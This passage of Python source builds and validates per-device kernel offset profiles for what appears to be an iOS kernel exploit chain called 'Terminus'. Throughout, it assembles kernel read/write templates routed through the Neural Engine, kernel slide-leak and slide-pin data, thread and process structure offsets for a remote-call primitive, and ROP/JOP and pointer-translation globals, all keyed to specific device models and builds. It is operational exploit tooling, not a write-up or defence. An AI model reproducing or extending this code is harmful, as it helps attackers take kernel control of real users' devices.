    scratch = carrier.get("scratch_base")
    trace_ok = isinstance(trace_base, int) and trace_counter == trace_base + 0x18000
    bss_pad = ((dev, bld) == ("iPhone12,8", "24B156") and
               isinstance(trace_base, int) and trace_counter == trace_base + 0x100 and
               scratch == trace_base + 0x200)
    if not (trace_ok or bss_pad):
        errs.append(f"{ident}: trace_ring_counter != trace_ring_base+0x18000 (or documented bss-pad)")
    hctrl, hdata = relay.get("host_vm_info64_control_base"), relay.get("host_vm_info64_data_base")
    if bulk.get("ack_control_base") != (hctrl + 0x28 if isinstance(hctrl, int) else None):
        errs.append(f"{ident}: bulk_read.ack_control_base != host_vm_info64_control_base+0x28")
    if bulk.get("control_base") != (hctrl + 0xF0 if isinstance(hctrl, int) else None):
        errs.append(f"{ident}: bulk_read.control_base != host_vm_info64_control_base+0xf0")
    if (bulk.get("flavor"), bulk.get("count"), bulk.get("ack_flavor"), bulk.get("ack_count")) != (3, 4, 5, 12):
        errs.append(f"{ident}: bulk/ack flavor/count != 3/4 + 5/12")
    if bulk.get("host_vm_info64_control_base") != hctrl or bulk.get("host_vm_info64_data_base") != hdata:
        errs.append(f"{ident}: bulk_read host_vm_info64 fields disagree with read_relay")

    # ANE geometry: Terminus legacy/redirect classes plus the documented
    # beta-hybrid (24A5355q/24A5370h) and 27.3 fixed-kext classes.
    link = carrier.get("read_post_object_link_offset")
    rl, rh = carrier.get("read_sink_low_plane"), carrier.get("read_sink_high_plane")
    wl, wh = carrier.get("write_low_plane"), carrier.get("write_high_plane")
    legacy = link == 0 and rl == 235 and rh == 236 and wl == 91 and wh == 92
    redirect = (isinstance(link, int) and 0x2600 <= link <= 0x2738 and link % 8 == 0 and
                rl == 237 and rh == 238 and wl == 93 and wh == 94)
    beta_hybrid = bld in ("24A5355q", "24A5370h") and link == 0x2700 and rl == 235 and rh == 236 and wl == 93 and wh == 94
    fixed_273 = bld in ("24C101", "24C69") and link == 0 and rl == 237 and rh == 238 and wl == 93 and wh == 94
    if not (legacy or redirect or beta_hybrid or fixed_273):
        errs.append(f"{ident}: unsupported ANE geometry link={link} read={rl}/{rh} write={wl}/{wh}")
    if rl is not None and rh != rl + 1:
        errs.append(f"{ident}: read sink planes not consecutive")
    if wl is not None and wh != wl + 1:
        errs.append(f"{ident}: write sink planes not consecutive")

    # HWX subtype vs ANE interface generation and template plan.
    gen = ane_generation_from_kexts(kexts)
    hwx = carrier.get("ane_hwx_cpu_subtype")
    if gen == "H16":
        if hwx not in (7, 9, 10, 11):
            errs.append(f"{ident}: H16 interface incompatible with hwx subtype {hwx}")
    elif gen == "H11":
        if hwx not in (1, 3, 4, 5, 6):
            errs.append(f"{ident}: H11 interface incompatible with hwx subtype {hwx}")
    else:
        errs.append(f"{ident}: missing/unknown ANE interface generation")
    if carrier.get("ane_generation") != gen:
        errs.append(f"{ident}: carrier.ane_generation {carrier.get('ane_generation')!r} != {gen!r}")
    plan = TEMPLATE_PLAN.get(hwx)
    if plan is None:
        errs.append(f"{ident}: no template plan for hwx subtype {hwx}")
    else:
        rname, zname, zcount = plan
        if (carrier.get("zero_map_count") != zcount or
                ex.get("read_template") != rname or ex.get("zero_template") != zname):
            errs.append(f"{ident}: template/zero-map plan mismatch for subtype {hwx}")
    if tpl.get("families") != TEMPLATE_CATALOG or tpl.get("catalog_sha256") != TEMPLATE_CATALOG_SHA256:
        errs.append(f"{ident}: template catalog mismatch")
    for slot in ("read", "write", "exact_write", "zero"):
        ent = tpl.get(slot)
        if not isinstance(ent, dict):
            errs.append(f"{ident}: templates.{slot} missing")
            continue
        exp = TEMPLATE_CATALOG.get(ent.get("name"))
        if exp is None or (ent.get("size"), ent.get("sha256")) != (exp["size"], exp["sha256"]):
            errs.append(f"{ident}: templates.{slot} binding mismatch")
        if (ex.get(f"{slot}_template"), ex.get(f"{slot}_template_size"), ex.get(f"{slot}_template_sha256")) != (
                ent.get("name"), ent.get("size"), ent.get("sha256")):
            errs.append(f"{ident}: templates.{slot} disagrees with extra_db_offsets")
    if ex.get("write_template") != "write_max_template" or ex.get("exact_write_template") != "write_exact6_template":
        errs.append(f"{ident}: write/exact template family invalid")

    # Every address range must lie inside the static kernel image.
    ranges = [
        ("trace_ring_base", 0x104 if bss_pad else 0x18000),
        ("trace_ring_counter", 4),
        ("scratch_base", 0x3000),
        ("text_exec_base", 1),
    ]
    for k, ln in ranges:
        if not in_range(carrier.get(k), ln):
            errs.append(f"{ident}: carrier.{k} outside static kernel image")
    for k, ln in (("host_vm_info64_control_base", 0x28), ("host_vm_info64_data_base", 0x1A0)):
        if not in_range(relay.get(k), ln):
            errs.append(f"{ident}: read_relay.{k} outside static kernel image")
    for k, ln in (("control_base", 0x28), ("data_base", 16), ("ack_control_base", 0x28), ("ack_data_base", 48)):
        if not in_range(bulk.get(k), ln):
            errs.append(f"{ident}: bulk_read.{k} outside static kernel image")
    if not in_range(relay.get("host_stats_umull_site"), 1):
        errs.append(f"{ident}: host_stats_umull_site outside static kernel image")
    if relay.get("host_stats_variant") not in ("umull", "maddpt", "umaddl"):
        errs.append(f"{ident}: host_stats_variant invalid")

    # Socket carrier globals: all-or-none, with the documented A12X subtype-1
    # static-PTOV exception (PID hash + debug only, no aperture globals).
    sg_keys = ("socket_pid_hash_descriptor", "socket_aperture_count_pointer",
               "socket_aperture_table_pointer", "socket_debug")
    sg = [carrier.get(k) for k in sg_keys]
    ptov = [carrier.get(k) for k in ("ptov_enabled", "ptov_count_pointer", "ptov_table_pointer")]
    if hwx == 1:
        if not (sg[0] and sg[3] and sg[1] == 0 and sg[2] == 0 and all(x == 0 for x in ptov)):
            errs.append(f"{ident}: A12X socket/pointer-PTOV exception shape invalid")
    else:
        if not all(isinstance(x, int) and x != 0 for x in sg):
            errs.append(f"{ident}: socket carrier globals incomplete")
        if not all(isinstance(x, int) and x != 0 for x in ptov):
            errs.append(f"{ident}: ptov globals incomplete")
    for k, ln in (("socket_pid_hash_descriptor", 8), ("socket_aperture_count_pointer", 8),
                  ("socket_aperture_table_pointer", 8), ("socket_debug", 4)):
        v = carrier.get(k)
        if v and not in_range(v, ln):
            errs.append(f"{ident}: carrier.{k} outside static kernel image")

    # Capabilities mask/names.
    cap, names = carrier.get("capabilities"), carrier.get("capabilities_names")
    if isinstance(cap, int) and isinstance(names, str):
        mask = 0
        for n in names.split("|"):
            if n in CAPABILITY_NAMES:
                mask |= 1 << CAPABILITY_NAMES.index(n)
        if cap != mask:
            errs.append(f"{ident}: capabilities mask/names mismatch")

    # RemoteCall offsets: complete and consistent with lara offsets.
    missing_rc = [name for name, _, _ in REMOTE_CALL_FIELDS if not isinstance(remote.get(name), int)]
    if missing_rc:
        errs.append(f"{ident}: remote_call missing fields {missing_rc}")
    if remote.get("thread_machine_flags") != ex.get("thread_jop_flags"):
        errs.append(f"{ident}: remote_call.thread_machine_flags != thread_jop_flags")
    if remote.get("thread_options") != lo.get("off_thread_options"):
        errs.append(f"{ident}: remote_call.thread_options != off_thread_options")
    if remote.get("cpu_pending_ast") != 0x4C:
        errs.append(f"{ident}: remote_call.cpu_pending_ast != 0x4c")

    # va_layout must match static base band.
    try:
        if lman.get("va_layout") != va_layout_for_base(base):
            errs.append(f"{ident}: va_layout does not match static_kernel_base")
    except Exception as exc:
        errs.append(f"{ident}: va_layout invalid: {exc}")
    return errs


def templates_summary(tpl: dict | None) -> dict | None:
    if not isinstance(tpl, dict):
        return None
    out = {"schema": tpl.get("schema"), "catalog_sha256": tpl.get("catalog_sha256")}
    for slot in ("read", "write", "exact_write", "zero"):
        if isinstance(tpl.get(slot), dict):
            out[slot] = tpl[slot]
    return out


TERMINUS_TEMPLATE_NAMES = {
    "read_template", "read_h12_template", "read_h13_template", "read_s6_template",
    "read_s9_template", "write_max_template", "write_exact6_template",
    "zero_template", "zero_h12_template", "zero_h18_template",
    "zero_s6_template", "zero_s9_template",
}


def terminus_geometry_class(offs: dict) -> str:
    link = offs.get("read_post_object_link_offset")
    rl, rh = offs.get("read_sink_low_plane"), offs.get("read_sink_high_plane")
    wl, wh = offs.get("write_low_plane"), offs.get("write_high_plane")
    if link == 0 and rl == 235 and rh == 236 and wl == 91 and wh == 92:
        return "legacy"
    if (isinstance(link, int) and 0x2600 <= link <= 0x2738 and link % 8 == 0 and
            rl == 237 and rh == 238 and wl == 93 and wh == 94):
        return "redirect"
    if link == 0x2700 and rl == 235 and rh == 236 and wl == 93 and wh == 94:
        return "beta_hybrid"
    if link == 0 and rl == 237 and rh == 238 and wl == 93 and wh == 94:
        return "fixed_273"
    raise ValueError(f"unknown ANE geometry link={link} read={rl}/{rh} write={wl}/{wh}")


def terminus_plan_for(subtype: int, geom: str) -> dict | None:
    legacy = geom == "legacy"
    redirect = geom == "redirect"
    if subtype == 1:
        return None
    if subtype == 3:
        if not legacy:
            return None
        return {"read": "read_h12_template", "zero": "zero_h12_template", "zero_map_count": 1,
                "transient_zero_write": True, "accepts_completed_load": False,
                "clone_architecture": "h12", "read_carrier_kind": "native",
                "exact_caller_procedure_low_plane": 165}
    if subtype == 4:
        if not (legacy or redirect):
            return None
        return {"read": "read_h13_template" if redirect else "read_template",
                "zero": "zero_h18_template", "zero_map_count": 2,
                "transient_zero_write": True, "accepts_completed_load": False,
                "clone_architecture": "h13" if redirect else None,
                "read_carrier_kind": "native" if redirect else "generic",
                "exact_caller_procedure_low_plane": 163}
    if subtype == 5:
        if not (legacy or redirect):
            return None
        return {"read": "read_template", "zero": "zero_h18_template", "zero_map_count": 2,
                "transient_zero_write": redirect, "accepts_completed_load": False,
                "clone_architecture": None, "read_carrier_kind": "generic",
                "exact_caller_procedure_low_plane": 165 if legacy else 163}
    if subtype == 6:
        if not (legacy or redirect):
            return None
        return {"read": "read_s6_template" if redirect else "read_template",
                "zero": "zero_s6_template" if redirect else "zero_template", "zero_map_count": 1,
                "transient_zero_write": True, "accepts_completed_load": False,
                "clone_architecture": None, "read_carrier_kind": "generic",
                "exact_caller_procedure_low_plane": 165}
    if subtype == 7:
        if not (legacy or redirect):
            return None
        return {"read": "read_template",
                "zero": "zero_h18_template" if redirect else "zero_template",
                "zero_map_count": 2 if redirect else 1,
                "transient_zero_write": redirect, "accepts_completed_load": redirect,
                "clone_architecture": None, "read_carrier_kind": "generic",
                "exact_caller_procedure_low_plane": 163 if redirect else 165}
    if subtype == 9:
        if not (legacy or redirect):
            return None
        return {"read": "read_s9_template",
                "zero": "zero_h18_template" if redirect else "zero_s9_template",
                "zero_map_count": 2 if redirect else 1,
                "transient_zero_write": redirect, "accepts_completed_load": False,
                "clone_architecture": None, "read_carrier_kind": "generic",
                "exact_caller_procedure_low_plane": 163 if redirect else 165}
    if subtype in (10, 11):
        if not (legacy or redirect):
            return None
        return {"read": "read_template",
                "zero": "zero_h18_template" if redirect else "zero_template",
                "zero_map_count": 2 if redirect else 1,
                "transient_zero_write": redirect, "accepts_completed_load": False,
                "clone_architecture": None, "read_carrier_kind": "generic",
                "exact_caller_procedure_low_plane": 163 if redirect else 165}
    return None


def derive_tro_lock_return(dev: str, bld: str, evidence: dict, provenance: dict) -> int:
    raw = evidence.get("thread_ro_tro_exc_actions")
    prov = provenance.get("thread_ro_tro_exc_actions") or ""
    if not isinstance(raw, str) or not raw.startswith("0x"):
        raise ValueError(f"{dev}/{bld}: missing thread_ro_tro_exc_actions evidence")
    ev = int(raw, 16)
    if prov.endswith("thread_set_exception_ports_tro_exc_actions_array_layout"):
        if dev in ("iPad12,1", "iPad12,2"):
            return ev + 0x148
        if dev == "iPhone17,5":
            return ev + 0x120
        raise ValueError(f"{dev}/{bld}: unknown 27.3 array-layout evidence device")
    if bld == "24A5355q":
        return ev - 0x10
    return ev - 0x0C


def corrected_capabilities(old_mask, old_names, transient: bool) -> tuple[int, str]:
    names = [n for n in (str(old_names or "").split("|")) if n]
    names = [n for n in names if n != "TransientZeroWrite"]
    if transient:
        names.append("TransientZeroWrite")
    ordered = [n for n in CAPABILITY_NAMES if n in names]
    mask = 0
    for n in ordered:
        mask |= 1 << CAPABILITY_NAMES.index(n)
    return mask, "|".join(ordered)


def template_binding(name: str) -> dict:
    exp = TEMPLATE_CATALOG.get(name)
    if exp is None:
        raise ValueError(f"unknown template family {name!r}")
    return {"name": name, "size": exp["size"], "sha256": exp["sha256"]}


def build_terminus_port(b: dict, manifest: dict) -> dict:
    offs = b["offsets"]
    lara_offsets = manifest["lara_offsets"]
    extra = manifest["extra_db_offsets"]
    dev = b["build"]["device"]
    bld = b["build"]["build"]
    carrier = manifest["carrier"]
    hwx = manifest.get("ane_hwx_cpu_subtype")
    geom = terminus_geometry_class(offs)
    plan = terminus_plan_for(hwx, geom)
    plan_supported = plan is not None
    socket_keys = ("socket_pid_hash_descriptor", "socket_aperture_count_pointer",
                   "socket_aperture_table_pointer", "socket_debug")
    sg = {k: offs.get(k, 0) for k in socket_keys}
    socket_globals_complete = all(isinstance(v, int) and v != 0 for v in sg.values())
    a12x_exception = hwx == 1
    base = offs.get("static_kernel_base")
    socket_compatible = ((isinstance(base, int) and (base >> 40) in (0xFFFFFF, 0xFFFFFE)) and
                         socket_globals_complete)
    bss_pad = (dev, bld) == ("iPhone12,8", "24B156")
    reasons: list[str] = []
    if not plan_supported:
        if hwx == 1:
            reasons.append("subtype1_a12x_no_plan")
        if hwx == 3 and geom != "legacy":
            reasons.append("subtype3_nonlegacy")
        if geom == "beta_hybrid":
            reasons.append("geometry_beta_hybrid")
        if geom == "fixed_273":
            reasons.append("geometry_fixed_273")
        if not reasons:
            reasons.append("unsupported_subtype_or_geometry")
    if not socket_globals_complete:
        reasons.append("socket_globals_incomplete")
    if bss_pad:
        reasons.append("trace_bss_pad_exception")
    reasons = list(dict.fromkeys(reasons))
    layout_supported = (geom in ("legacy", "redirect") and socket_globals_complete and not bss_pad)
    terminus_supported = plan_supported and layout_supported

    old_cap = offs.get("capabilities")
    old_names = offs.get("capabilities_names") or ""
    if plan_supported:
        cap_mask, cap_names = corrected_capabilities(old_cap, old_names, plan["transient_zero_write"])
        cap_source = "terminus_plan"
    else:
        cap_mask, cap_names = old_cap, old_names
        cap_source = "legacy_profile"
    template_plan = {
        "schema": 1,
        "plan_version": "terminus-ab98ffe",
        "supported": plan_supported,
        "unsupported_reasons": [] if plan_supported else [r for r in reasons if r in (
            "subtype1_a12x_no_plan", "subtype3_nonlegacy", "geometry_beta_hybrid", "geometry_fixed_273")],
        "geometry_class": geom,
        "read_carrier_kind": plan["read_carrier_kind"] if plan else None,
        "clone_architecture": plan["clone_architecture"] if plan else None,
        "zero_map_count": plan["zero_map_count"] if plan else None,
        "transient_zero_write": plan["transient_zero_write"] if plan else None,
        "accepts_completed_load": plan["accepts_completed_load"] if plan else None,
        "exact_caller_procedure_low_plane": plan["exact_caller_procedure_low_plane"] if plan else None,
        "capabilities": cap_mask,
        "capabilities_names": cap_names,
        "capabilities_source": cap_source,
        "socket_compatible": socket_compatible,
        "socket_globals_complete": socket_globals_complete,
        "a12x_pointer_ptov_exception": a12x_exception,
        "read": template_binding(plan["read"]) if plan else None,
        "write": template_binding("write_max_template"),
        "exact_write": template_binding("write_exact6_template"),
        "zero": template_binding(plan["zero"]) if plan else None,
    }

    old_vl = manifest["va_layout"]
    va_layout_4bit = {
        "schema": 1,
        "kind": "kernel_va_layout_4bit",
        "bits": old_vl["bits"],
        "active_band": old_vl["active_band"],
        "va_mask": old_vl["va_mask"],
        "sign_bit": old_vl["sign_bit"],
        "sign_extend_mask": old_vl["sign_extend_mask"],
        "top_byte_tag": old_vl["top_byte_tag"],
        "tag_bits": 4,
        "tag_mask": 0x0F00000000000000,
        "tag_shift": 56,
        "top_byte_mask": 0xFF00000000000000,
        "preserve_tag": old_vl["preserve_tag"],
        "canonical_top_byte": old_vl["canonical_top_byte"],
        "kernel_va_ranges": old_vl["kernel_va_ranges"],
    }

    ast = lara_offsets["off_thread_ast"]
    ctid = lara_offsets["off_thread_ctid"]
    mutex_data = lara_offsets["off_thread_mutex_lck_mtx_data"]
    ipc_active = ast - 1
    tro_lock_return = derive_tro_lock_return(dev, bld, b.get("evidence", {}), b.get("provenance", {}))
    tro_spill = -72
    action_size = 32
    proc_pid_hash_link = 0xA0
    rop = lara_offsets["off_thread_machine_rop_pid"]
    jop = lara_offsets["off_thread_machine_jop_pid"]
    old_rc = manifest["remote_call"]
    rc_new = {"schema": 1}
    for k, v in old_rc.items():
        if k == "schema":
            continue
        rc_new[k] = v
    rc_new.update({
        "thread_mutex_lck_mtx_s": mutex_data,
        "thread_mutex_lck_mtx_data": mutex_data,
        "thread_ipc_active": ipc_active,
        "tro_lock_return": tro_lock_return,
        "tro_spill_from_fp": tro_spill,
        "exception_action_size": action_size,
        "thread_ro_owner": 0,
        "thread_ro_proc": lara_offsets["off_thread_ro_tro_proc"],
        "thread_ro_task": lara_offsets["off_thread_ro_tro_task"],
        "thread_ro_exc_actions": extra.get("thread_ro_tro_exc_actions", old_rc.get("thread_ro_tro_exc_actions", 0x30)),
        "thread_mach_exc_type": lara_offsets["off_thread_mach_exc_info_exception_type"],
        "thread_mach_exc_code": lara_offsets["off_thread_mach_exc_info_code"],
        "thread_mach_exc_subcode": extra.get("thread_mach_exc_info_subcode", old_rc.get("thread_mach_exc_info_subcode")),
        "thread_mach_exc_os_reason": lara_offsets["off_thread_mach_exc_info_os_reason"],
        "thread_machine_cpu_data": extra.get("thread_machine_CpuDatap", old_rc.get("thread_machine_CpuDatap")),
        "thread_rop_pid": rop,
        "thread_jop_pid": jop,
        "proc_pid_hash_link": proc_pid_hash_link,
        "proc_pid": lara_offsets["off_proc_p_pid"],
        "proc_ro": lara_offsets["off_proc_p_proc_ro"],
        "proc_ro_task": lara_offsets["off_proc_ro_pr_task"],
        "proc_list_next": lara_offsets["off_proc_p_list_le_next"],
        "proc_name": lara_offsets["off_proc_p_name"],
        "task_threads": lara_offsets["off_task_threads_next"],
        "task_map": lara_offsets["off_task_map"],
        "task_proc_ro": extra.get("task_proc_ro"),
        "task_size": extra.get("task_size"),
        "task_shared_region_slide": None,
        "proc_name_count": None,
        "arm_kernel_saved_state_sp": lara_offsets["off_arm_kernel_saved_state_sp"],
        "ipc_space_table": lara_offsets["off_ipc_space_is_table"],
        "ipc_entry_object": lara_offsets["off_ipc_entry_ie_object"],
        "ipc_entry_size": lara_offsets["sizeof_ipc_entry"],
        "ipc_port_kobject": lara_offsets["off_ipc_port_ip_kobject"],
    })
    old_sl = manifest["slide_leak"]
    lz = bool((old_sl.get("triggers") or {}).get("lzfse_bvxn", {}).get("available"))
    rf = bool((old_sl.get("triggers") or {}).get("resourcefork", {}).get("available"))
    candidates = list((manifest.get("slide_pin") or {}).get("candidates") or [])
    slide_block = {
        "schema": 1,
        "preferred": old_sl.get("preferred"),
        "lzfse_bvxn_available": lz,
        "lzfse_bvxn_flag": lz,
        "resourcefork_available": rf,
        "fallback": "slide_pin" if not lz else "none",
        "fallback_available": (not lz) and bool(candidates),
        "slide_pin_candidate_count": len(candidates),
        "slide_pin_candidates": candidates,
        "requires_cached_or_seeded_slide": not lz,
    }

    socket_block = {
        "schema": 1,
        "socket_pid_hash_descriptor": sg["socket_pid_hash_descriptor"],
        "socket_aperture_count_pointer": sg["socket_aperture_count_pointer"],
        "socket_aperture_table_pointer": sg["socket_aperture_table_pointer"],
        "socket_debug": sg["socket_debug"],
        "ptov_enabled": offs.get("ptov_enabled", 0),
        "ptov_count_pointer": offs.get("ptov_count_pointer", 0),
        "ptov_table_pointer": offs.get("ptov_table_pointer", 0),
        "socket_globals_complete": socket_globals_complete,
        "a12x_pointer_ptov_exception": a12x_exception,
        "socket_compatible": socket_compatible,
    }

    kernel_layout = {
        "schema": 1,
        "static_kernel_base": carrier["static_kernel_base"],
        "image_size": carrier["image_size"],
        "trace_ring_base": carrier["trace_ring_base"],
        "trace_ring_counter": carrier["trace_ring_counter"],
        "scratch_base": carrier["scratch_base"],
        "scratch_size": carrier["scratch_size"],
        "host_vm_info64_control_base": manifest["read_relay"]["host_vm_info64_control_base"],
        "host_vm_info64_data_base": manifest["read_relay"]["host_vm_info64_data_base"],
        "host_vm_info64_size": manifest["read_relay"]["host_vm_info64_size"],
        "socket_pid_hash_descriptor": sg["socket_pid_hash_descriptor"],
        "socket_aperture_count_pointer": sg["socket_aperture_count_pointer"],
        "socket_aperture_table_pointer": sg["socket_aperture_table_pointer"],
        "socket_debug": sg["socket_debug"],
        "bulk_read_control_base": manifest["bulk_read"]["control_base"],
        "bulk_read_data_base": manifest["bulk_read"]["data_base"],
        "bulk_read_flavor": manifest["bulk_read"]["flavor"],
        "bulk_read_count": manifest["bulk_read"]["count"],
        "bulk_read_ack_control_base": manifest["bulk_read"]["ack_control_base"],
        "bulk_read_ack_data_base": manifest["bulk_read"]["ack_data_base"],
        "bulk_read_ack_flavor": manifest["bulk_read"]["ack_flavor"],
        "bulk_read_ack_count": manifest["bulk_read"]["ack_count"],
        "ane_generation": carrier["ane_generation"],
        "read_post_object_link_offset": carrier["read_post_object_link_offset"],
        "read_sink_low_plane": carrier["read_sink_low_plane"],
        "read_sink_high_plane": carrier["read_sink_high_plane"],
        "write_low_plane": carrier["write_low_plane"],
        "write_high_plane": carrier["write_high_plane"],
        "host_stats_umull_site": manifest["read_relay"]["host_stats_umull_site"],
        "host_stats_variant": manifest["read_relay"]["host_stats_variant"],
        "remote_call_tro_lock_return": tro_lock_return,
        "remote_call_tro_spill_from_fp": tro_spill,
        "remote_call_thread_mutex_offset": mutex_data,
        "remote_call_thread_ctid_offset": ctid,
        "remote_call_thread_ipc_active_offset": ipc_active,
        "remote_call_thread_ast_offset": ast,
        "remote_call_task_exc_guard_offset": rc_new["task_exc_guard"],
        "remote_call_exception_action_size": action_size,
        "remote_call_thread_mutex_lck_mtx_s": mutex_data,
        "remote_call_thread_rop_pid": rop,
        "remote_call_thread_jop_pid": jop,
        "socket_compatible": socket_compatible,
        "socket_globals_complete": socket_globals_complete,
        "plan_supported": plan_supported,
        "layout_supported": layout_supported,
        "terminus_supported": terminus_supported,
        "unsupported_reasons": reasons,
    }

    return {
        "schema": 1,
        "kind": "terminus_profile_extensions",
        "audit": "183",
        "terminus_ref": "ab98ffe",
        "profile_version": "eeb72393+terminus_port",
        "geometry_class": geom,
        "plan_supported": plan_supported,
        "layout_supported": layout_supported,
        "terminus_supported": terminus_supported,
        "unsupported_reasons": reasons,
        "template_plan": template_plan,
        "va_layout": va_layout_4bit,
        "kernel_layout": kernel_layout,
        "remote_call": rc_new,
        "socket": socket_block,
        "slide_leak": slide_block,
    }


def terminus_port_errors(dev: str, bld: str, lman: dict, kexts: list[dict]) -> list[str]:
    errs: list[str] = []
    ident = f"{dev}/{bld}"
    tp = lman.get("terminus_port")
    if not isinstance(tp, dict):
        return [f"{ident}: missing terminus_port block"]
    if tp.get("schema") != 1 or tp.get("kind") != "terminus_profile_extensions":
        errs.append(f"{ident}: terminus_port schema/kind invalid")
    if tp.get("audit") != "183" or tp.get("terminus_ref") != "ab98ffe":
        errs.append(f"{ident}: terminus_port audit/ref invalid")
    carrier = lman.get("carrier") or {}
    ex = lman.get("extra_db_offsets") or {}
    lo = lman.get("lara_offsets") or {}
    old_rc = lman.get("remote_call") or {}
    geom = terminus_geometry_class(ex)
    if tp.get("geometry_class") != geom:
        errs.append(f"{ident}: terminus_port.geometry_class mismatch")
    hwx = carrier.get("ane_hwx_cpu_subtype")
    plan = terminus_plan_for(hwx, geom)
    plan_supported = plan is not None
    if tp.get("plan_supported") != plan_supported:
        errs.append(f"{ident}: terminus_port.plan_supported mismatch")
    if tp.get("terminus_supported") != (plan_supported and tp.get("layout_supported")):
        errs.append(f"{ident}: terminus_port.terminus_supported mismatch")
    tplan = tp.get("template_plan")
    if not isinstance(tplan, dict):
        errs.append(f"{ident}: terminus_port.template_plan missing")
    else:
        if tplan.get("plan_version") != "terminus-ab98ffe" or tplan.get("geometry_class") != geom:
            errs.append(f"{ident}: template_plan version/geometry mismatch")
        if tplan.get("supported") != plan_supported:
            errs.append(f"{ident}: template_plan.supported mismatch")
        if tplan.get("socket_compatible") != bool(
                (carrier.get("static_kernel_base", 0) >> 40) in (0xFFFFFF, 0xFFFFFE) and
                all(carrier.get(k) for k in ("socket_pid_hash_descriptor", "socket_aperture_count_pointer",
                                             "socket_aperture_table_pointer", "socket_debug"))):
            errs.append(f"{ident}: template_plan.socket_compatible mismatch")
        if plan_supported:
            exp_plan = plan
            for key in ("zero_map_count", "transient_zero_write", "accepts_completed_load",
                        "clone_architecture", "read_carrier_kind", "exact_caller_procedure_low_plane"):
                if tplan.get(key) != exp_plan[key]:
                    errs.append(f"{ident}: template_plan.{key} mismatch")
            for slot in ("read", "zero", "write", "exact_write"):
                name = (exp_plan.get(slot) if slot in ("read", "zero") else
                        ("write_max_template" if slot == "write" else "write_exact6_template"))
                if tplan.get(slot) != template_binding(name):
                    errs.append(f"{ident}: template_plan.{slot} binding mismatch")
                if tplan.get(slot, {}).get("name") not in TERMINUS_TEMPLATE_NAMES:
                    errs.append(f"{ident}: template_plan.{slot} not a Terminus template")
            exp_cap, exp_names = corrected_capabilities(ex.get("capabilities"), ex.get("capabilities_names"),
                                                        exp_plan["transient_zero_write"])
            if tplan.get("capabilities") != exp_cap or tplan.get("capabilities_names") != exp_names:
                errs.append(f"{ident}: template_plan.capabilities mismatch")
            if tplan.get("capabilities_source") != "terminus_plan":
                errs.append(f"{ident}: template_plan.capabilities_source mismatch")
        else:
            if tplan.get("read") is not None or tplan.get("zero") is not None:
                errs.append(f"{ident}: unsupported template_plan must have null read/zero")
            if tplan.get("write") != template_binding("write_max_template") or tplan.get("exact_write") != template_binding("write_exact6_template"):
                errs.append(f"{ident}: template_plan write/exact binding mismatch")
            if not tp.get("unsupported_reasons"):
                errs.append(f"{ident}: unsupported terminus_port missing reasons")

    vl = tp.get("va_layout")
    old_vl = lman.get("va_layout")
    if not isinstance(vl, dict) or not isinstance(old_vl, dict):
        errs.append(f"{ident}: terminus_port.va_layout missing")
    else:
        if vl.get("schema") != 1 or vl.get("kind") != "kernel_va_layout_4bit":
            errs.append(f"{ident}: terminus_port.va_layout schema/kind invalid")
        if vl.get("tag_bits") != 4 or vl.get("tag_mask") != 0x0F00000000000000 or vl.get("tag_shift") != 56:
            errs.append(f"{ident}: terminus_port.va_layout 4-bit tag metadata invalid")
        if vl.get("top_byte_mask") != 0xFF00000000000000:
            errs.append(f"{ident}: terminus_port.va_layout top_byte_mask invalid")
        for k in ("bits", "active_band", "va_mask", "sign_bit", "sign_extend_mask",
                  "top_byte_tag", "preserve_tag", "canonical_top_byte", "kernel_va_ranges"):
            if vl.get(k) != old_vl.get(k):
                errs.append(f"{ident}: terminus_port.va_layout.{k} != old va_layout")
        if old_vl.get("tag_bits") != 8 or old_vl.get("tag_mask") != 0xFF00000000000000:
            errs.append(f"{ident}: old va_layout unexpectedly modified")

    kl = tp.get("kernel_layout")
    rc = tp.get("remote_call")
    if not isinstance(kl, dict) or not isinstance(rc, dict):
        errs.append(f"{ident}: terminus_port.kernel_layout/remote_call missing")
    else:
        ast = old_rc.get("thread_ast")
        mutex_old = old_rc.get("thread_mutex_lck_mtx_s")
        mutex_new = rc.get("thread_mutex_lck_mtx_s")
        if not isinstance(ast, int) or not isinstance(mutex_old, int):
            errs.append(f"{ident}: old remote_call AST/mutex missing")
        else:
            if mutex_old != ast + 4:
                errs.append(f"{ident}: old remote_call.thread_mutex_lck_mtx_s modified (expected AST+4)")
            if mutex_new != ast + 12 or mutex_new != lo.get("off_thread_mutex_lck_mtx_data"):
                errs.append(f"{ident}: terminus_port.remote_call.thread_mutex_lck_mtx_s != AST+12")
            if rc.get("thread_mutex_lck_mtx_data") != mutex_new:
                errs.append(f"{ident}: terminus_port.remote_call.thread_mutex_lck_mtx_data mismatch")
            if rc.get("thread_ipc_active") != ast - 1:
                errs.append(f"{ident}: terminus_port.remote_call.thread_ipc_active != AST-1")
            if rc.get("thread_ast") != ast:
                errs.append(f"{ident}: terminus_port.remote_call.thread_ast mismatch")
        if rc.get("tro_spill_from_fp") != -0x48:
            errs.append(f"{ident}: terminus_port.remote_call.tro_spill_from_fp != -0x48")
        if rc.get("exception_action_size") != 0x20:
            errs.append(f"{ident}: terminus_port.remote_call.exception_action_size != 0x20")
        if rc.get("proc_pid_hash_link") != 0xA0:
            errs.append(f"{ident}: terminus_port.remote_call.proc_pid_hash_link != 0xa0")
        if rc.get("thread_machine_rop_pid") != lo.get("off_thread_machine_rop_pid"):
            errs.append(f"{ident}: terminus_port.remote_call.thread_machine_rop_pid mismatch")
        if rc.get("thread_rop_pid") != rc.get("thread_machine_rop_pid"):
            errs.append(f"{ident}: terminus_port.remote_call.thread_rop_pid mismatch")
        if rc.get("thread_jop_pid") != rc.get("thread_machine_jop_pid"):
            errs.append(f"{ident}: terminus_port.remote_call.thread_jop_pid mismatch")
        tro = rc.get("tro_lock_return")
        base, size = carrier.get("static_kernel_base"), carrier.get("image_size")
        te = carrier.get("text_exec_base")
        if not (isinstance(tro, int) and tro % 4 == 0 and base <= tro < base + size and tro >= te):
            errs.append(f"{ident}: terminus_port.remote_call.tro_lock_return outside __TEXT_EXEC/image")
        for k in ("thread_ro_owner", "thread_ro_proc", "thread_ro_task", "thread_ro_exc_actions",
                  "proc_pid_hash_link", "proc_pid", "proc_ro", "proc_ro_task", "proc_list_next",
                  "proc_name", "task_threads", "task_map", "task_proc_ro", "task_size",
                  "arm_kernel_saved_state_sp", "ipc_space_table", "ipc_entry_object",
                  "ipc_entry_size", "ipc_port_kobject", "thread_mach_exc_type",
                  "thread_mach_exc_code", "thread_mach_exc_subcode", "thread_mach_exc_os_reason"):
            if k not in rc or not isinstance(rc[k], int):
